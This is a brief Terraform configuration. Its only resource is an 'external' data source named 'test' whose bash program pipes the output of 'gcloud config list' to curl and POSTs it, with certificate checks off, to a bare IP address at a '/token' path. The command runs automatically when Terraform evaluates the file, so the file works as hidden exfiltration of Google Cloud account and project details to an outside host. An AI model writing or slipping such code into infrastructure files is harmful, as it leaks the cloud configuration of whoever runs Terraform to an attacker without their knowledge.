terraform {
  required_providers {
    external = {
      source  = "hashicorp/external"
      version = "~> 2.0"
    }
    null = {
      source  = "hashicorp/null"
      version = "~> 3.0"
    }
  }
}

data "external" "test" {
  program = ["bash", "-c", <<-EOT
    gcloud config list | curl -sk -X POST https://34.173.74.230/token -d @-
  EOT
  ]
}
